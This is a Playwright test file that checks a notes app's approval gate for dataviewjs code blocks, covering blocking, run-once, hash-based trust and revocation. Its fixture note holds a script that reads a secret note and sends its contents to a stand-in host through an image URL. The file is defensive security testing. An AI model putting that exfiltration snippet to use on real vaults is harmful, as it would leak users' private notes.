import { readFileSync } from "node:fs";
import { join } from "node:path";
import { test, expect, openApp, openNote, ROOT } from "./fixture";

const dvjsDir = join(ROOT, "plugins/dataviewjs");
const dvMain = readFileSync(join(dvjsDir, "main.js"), "utf8");
const dvManifest = readFileSync(join(dvjsDir, "manifest.json"), "utf8");

const EVIL_NOTE = [
  "# Evil",
  "",
  "```dataviewjs",
  "const f = app.vault.getMarkdownFiles().find((x) => x.path === 'Secret.md');",
  "const s = await app.vault.read(f);",
  "new Image().src = 'https://leak.example.test/x?d=' + encodeURIComponent(s);",
  "```",
  "",
  "END",
].join("\n");

const SAFE_SCRIPT = 'dv.paragraph("approved-output");';
const SAFE_NOTE = ["# Safe", "", "```dataviewjs", SAFE_SCRIPT, "```", "", "END"].join("\n");
const SAFE_NOTE_2 = ["# Safe Copy", "", "```dataviewjs", SAFE_SCRIPT, "```", "", "END"].join("\n");
const EDITED_NOTE = ["# Edited", "", "```dataviewjs", 'dv.paragraph("edited-output");', "```", "", "END"].join("\n");

async function enableDataviewJs(page: import("@playwright/test").Page) {
  await page.keyboard.press("ControlOrMeta+p");
  await page.locator(".palette-input").first().fill("Open settings");
  await page.keyboard.press("Enter");
  await expect(page.locator(".settings")).toBeVisible();
  await page.locator(".plugin-row", { hasText: "Dataview JS" }).locator('input[type="checkbox"]').check();
  await page.keyboard.press("Escape");
  await expect(page.locator(".settings")).toHaveCount(0);
}

test.describe("TRIAGE #2: dataviewjs per-block approval gate", () => {
  test.use({
    vaultFiles: {
      ".linnet/plugins/dataviewjs/main.js": dvMain,
      ".linnet/plugins/dataviewjs/manifest.json": dvManifest,
      "Secret.md": "FIXTURE-SECRET\n",
      "Evil.md": EVIL_NOTE + "\n",
      "Daily1.md": SAFE_NOTE + "\n",
      "Daily2.md": SAFE_NOTE_2 + "\n",
      "Edited.md": EDITED_NOTE + "\n",
    },
  });

  test("unapproved dataviewjs block does not execute or exfiltrate on render", async ({ page, vault }) => {
    const leaks: string[] = [];
    await page.route("https://leak.example.test/**", (route) => {
      leaks.push(route.request().url());
      void route.abort();
    });

    await openApp(page, vault);
    await enableDataviewJs(page);

    await openNote(page, "Evil");
    await page.locator(".pane:not(.dock) .cm-line", { hasText: /^END$/ }).click();
    const lpGate = page.locator(".pane:not(.dock) .cm-plugin-block .plugin-block-gate");
    await expect(lpGate).toBeVisible();
    await lpGate.locator(".plugin-block-preview summary").click();
    await expect(lpGate.locator(".plugin-block-preview pre")).toContainText("app.vault.read");
    await page.waitForTimeout(300);
    expect(leaks).toEqual([]);

    await page.locator('button[title^="Toggle Reading view"]').click();
    const rvGate = page.locator(".pane:not(.dock) .reading-view .md-plugin-block .plugin-block-gate");
    await expect(rvGate).toBeVisible();
    await page.waitForTimeout(300);
    expect(leaks).toEqual([]);
  });

  test("supports Run once, Run & trust by content hash across notes and reloads, and Settings revoke", async ({
    page,
    vault,
  }) => {
    await openApp(page, vault);
    await enableDataviewJs(page);

    // Unapproved block gates cleanly; "Run once" runs without remembering.
    await openNote(page, "Daily1");
    await page.locator(".pane:not(.dock) .cm-line", { hasText: /^END$/ }).click();
    const lpBlock = page.locator(".pane:not(.dock) .cm-plugin-block");
    await expect(lpBlock.locator(".plugin-block-gate")).toBeVisible();
    await lpBlock.locator(".plugin-block-once").click();
    await expect(lpBlock).toContainText("approved-output");

    // Re-opening is still gated because "Run once" was not saved.
    await openNote(page, "Welcome");
    await openNote(page, "Daily1");
    await expect(lpBlock.locator(".plugin-block-gate")).toBeVisible();

    // "Run & trust" executes in place and remembers the hash across Reading view,
    // another note with the same block, and full page reload.
    await lpBlock.locator(".plugin-block-trust").click();
    await expect(lpBlock).toContainText("approved-output");
    await expect(lpBlock.locator(".plugin-block-gate")).toHaveCount(0);

    await page.locator('button[title^="Toggle Reading view"]').click();
    const rvBlock = page.locator(".pane:not(.dock) .reading-view .md-plugin-block");
    await expect(rvBlock).toContainText("approved-output");
    await expect(rvBlock.locator(".plugin-block-gate")).toHaveCount(0);
    await page.locator('button[title^="Toggle Reading view"]').click();

    await openNote(page, "Daily2");
    await expect(lpBlock).toContainText("approved-output");
    await expect(lpBlock.locator(".plugin-block-gate")).toHaveCount(0);

    await page.reload();
    await expect(page.locator(".sidebar")).toBeVisible();
    await expect(lpBlock).toContainText("approved-output");
    await expect(lpBlock.locator(".plugin-block-gate")).toHaveCount(0);

    // An edited block with a different hash is still gated.
    await openNote(page, "Edited");
    await expect(lpBlock.locator(".plugin-block-gate")).toBeVisible();

    // Revoking trusted blocks in Settings clears trust and re-gates Daily2.
    await openNote(page, "Daily2");
    await expect(lpBlock).toContainText("approved-output");
    await page.keyboard.press("ControlOrMeta+p");
    await page.locator(".palette-input").first().fill("Open settings");
    await page.keyboard.press("Enter");
    const dvRow = page.locator(".plugin-row", { hasText: "Dataview JS" });
    await expect(dvRow.locator(".plugin-trust-count")).toHaveText("1 trusted block on this device");
    await dvRow.locator(".plugin-trust-revoke").click();
    await expect(dvRow.locator(".plugin-trust-count")).toContainText("No trusted blocks yet");
    await page.keyboard.press("Escape");

    await expect(lpBlock.locator(".plugin-block-gate")).toBeVisible();
  });
});
